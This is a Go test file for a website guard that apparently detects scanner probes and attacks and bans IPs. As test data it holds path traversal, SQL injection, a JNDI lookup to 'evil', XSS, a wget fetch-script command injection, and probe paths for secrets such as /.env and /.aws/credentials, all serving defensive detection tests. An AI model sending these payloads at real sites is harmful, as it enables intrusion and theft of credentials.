package service

import (
	"testing"
	"time"

	"github.com/1Panel-dev/1Panel/agent/app/dto"
)

func newTestGuard(cfg dto.WebsiteGuardConfig) *websiteGuardState {
	g := &websiteGuardState{
		loaded: true,
		cfg:    cfg,
		bans:   map[string]*dto.WebsiteGuardBan{},
		tracks: map[string]*guardTrack{},
	}
	g.compile()
	return g
}

func testLoc() *geoLoc { return &geoLoc{iso: "US", countryEn: "United States"} }

func TestGuardProbeAndAttackPatterns(t *testing.T) {
	probes := []string{
		"/.env", "/.git/config", "/wp-config.php.bak", "/backup.sql", "/site.zip",
		"/phpmyadmin/index.php", "/xmlrpc.php", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
		"/actuator/env", "/cgi-bin/luci", "/phpinfo.php", "/.aws/credentials", "/shell.php",
	}
	for _, p := range probes {
		if !guardProbeRe.MatchString(p) {
			t.Errorf("probe not matched: %s", p)
		}
	}
	attacks := []string{
		"/index.php?file=../../../../etc/passwd",
		"/?id=1 union select 1,2,3",
		"/?x=${jndi:ldap://evil/a}",
		"/index.php?s=/index/\\think\\app/invokefunction",
		"/?q=<script>alert(1)</script>",
		"/cgi?cmd=;wget http://x/a.sh",
	}
	for _, a := range attacks {
		if !guardAttackRe.MatchString(guardDecode(a)) {
			t.Errorf("attack not matched: %s", a)
		}
	}
	normal := []string{
		"/", "/index.html", "/api/v1/users?page=2", "/static/app.3f2a.js", "/blog/how-to-select-from-a-list",
		"/wp-content/uploads/2026/12/photo.jpg", "/environment", "/search?q=union+station", "/products/env-sensor",
	}
	for _, n := range normal {
		l := guardDecode(n)
		if guardProbeRe.MatchString(l) || guardAttackRe.MatchString(l) {
			t.Errorf("false positive: %s", n)
		}
	}
}

func TestGuardBansScannerAfterThreshold(t *testing.T) {
	cfg := defaultGuardConfig()
	cfg.Enable = true
	g := newTestGuard(cfg)
	now := time.Now()
	ip := "203.0.113.7"
	for i := 0; i < cfg.MaxProbe-1; i++ {
		g.observe(ip, "a.com", "GET", "/.env", 404, now, testLoc)
	}
	if _, ok := g.bans[ip]; ok {
		t.Fatalf("banned too early")
	}
	g.observe(ip, "a.com", "GET", "/.git/config", 404, now, testLoc)
	b, ok := g.bans[ip]
	if !ok || b.Reason != guardReasonProbe || b.ExpireAt == 0 || len(b.Samples) == 0 {
		t.Fatalf("expected probe ban, got %+v", b)
	}
	if string(g.renderDeny()) == "" || !g.dirty {
		t.Fatalf("deny list not marked for rewrite")
	}
}

func TestGuardIgnoresServedPathsWhitelistAndOldLines(t *testing.T) {
	cfg := defaultGuardConfig()
	cfg.Enable = true
	cfg.Whitelist = []string{"198.51.100.0/24"}
	g := newTestGuard(cfg)
	now := time.Now()
	// A site that really serves /xmlrpc.php (200) is not probing.
	for i := 0; i < 50; i++ {
		g.observe("203.0.113.8", "a.com", "POST", "/xmlrpc.php", 200, now, testLoc)
	}
	// Whitelisted range is never banned.
	for i := 0; i < 50; i++ {
		g.observe("198.51.100.9", "a.com", "GET", "/?a=../../etc/passwd", 403, now, testLoc)
	}
	// Lines older than the window (log history at startup) never ban.
	old := now.Add(-time.Duration(cfg.Window+60) * time.Second)
	for i := 0; i < 50; i++ {
		g.observe("203.0.113.9", "a.com", "GET", "/.env", 404, old, testLoc)
	}
	// Private addresses are exempt.
	for i := 0; i < 50; i++ {
		g.observe("192.168.1.5", "a.com", "GET", "/.env", 404, now, testLoc)
	}
	if len(g.bans) != 0 {
		t.Fatalf("unexpected bans: %v", g.bans)
	}
}

func TestGuardAttackBanAndExpiry(t *testing.T) {
	cfg := defaultGuardConfig()
	cfg.Enable = true
	cfg.BanMinutes = 1
	g := newTestGuard(cfg)
	now := time.Now()
	for i := 0; i < cfg.MaxAttack; i++ {
		g.observe("203.0.113.10", "a.com", "GET", "/?x=%24%7Bjndi%3Aldap%3A%2F%2Fe%2Fa%7D", 400, now, testLoc)
	}
	if b := g.bans["203.0.113.10"]; b == nil || b.Reason != guardReasonAttack {
		t.Fatalf("expected attack ban, got %+v", b)
	}
	g.expire(now.Add(2 * time.Minute).Unix())
	if len(g.bans) != 0 {
		t.Fatalf("ban did not expire")
	}
}

func TestGuardWindowSlides(t *testing.T) {
	cfg := defaultGuardConfig()
	cfg.Enable = true
	cfg.Window = 60
	cfg.MaxNotFound = 5
	g := newTestGuard(cfg)
	base := time.Now().Add(-50 * time.Second)
	// 4 misses, then a 5th 40s later: still inside the 60s window, so it bans.
	for i := 0; i < 4; i++ {
		g.observe("203.0.113.11", "a.com", "GET", "/missing", 404, base, testLoc)
	}
	if len(g.bans) != 0 {
		t.Fatal("banned below threshold")
	}
	g.observe("203.0.113.11", "a.com", "GET", "/missing", 404, base.Add(40*time.Second), testLoc)
	if b := g.bans["203.0.113.11"]; b == nil || b.Reason != guardReasonNotFound {
		t.Fatalf("expected notfound ban, got %+v", b)
	}
}
